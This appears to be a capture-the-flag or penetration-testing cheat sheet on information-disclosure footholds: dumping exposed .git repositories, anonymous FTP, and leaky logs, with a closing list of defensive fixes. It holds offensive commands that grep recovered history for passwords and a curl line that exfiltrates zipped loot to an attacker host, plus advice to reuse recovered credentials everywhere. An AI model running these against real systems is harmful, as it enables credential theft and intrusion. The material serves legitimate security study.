# Information Disclosure

No exploit needed — the box hands over the foothold. ~3 boxes: an exposed source repo, anonymous
file access, verbose logs.

## The sources that paid off

```bash
# exposed .git → reconstruct history, recover committed (even deleted) secrets
git-dumper http://$TARGET/.git ./loot && git -C loot log -p | grep -i -A3 pass
# anonymous FTP → pull logs/configs that leak endpoints or creds
ftp $TARGET            # user: anonymous ; then `passive` + `get`
# verbose logs / configs → plaintext DB and service creds, even a root password in a warning
```

For reconstructing an exposed `.git`:
[PayloadsAllTheThings — Insecure Source Code Management](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Source%20Code%20Management).

## Habit

Compress and exfiltrate large artefacts for **offline** analysis rather than grepping over a
fragile shell:

```bash
python3 -m zipfile -c loot.zip target.git && curl -F files=@loot.zip http://$KALI/
```

Treat every recovered string as a credential and try it everywhere — these disclosures kept
chaining into lateral movement and root.

## Root cause & fix

Sensitive artefacts (VCS metadata, logs, backups, config) left web-reachable or anonymous,
with secrets in plaintext.

**Fix (blue team):** block `/.git` and keep VCS metadata out of web roots; disable anonymous
FTP (prefer SFTP); scrub secrets from logs and keep logs non-web-reachable; no plaintext
secrets at rest; secret-scanning in CI.
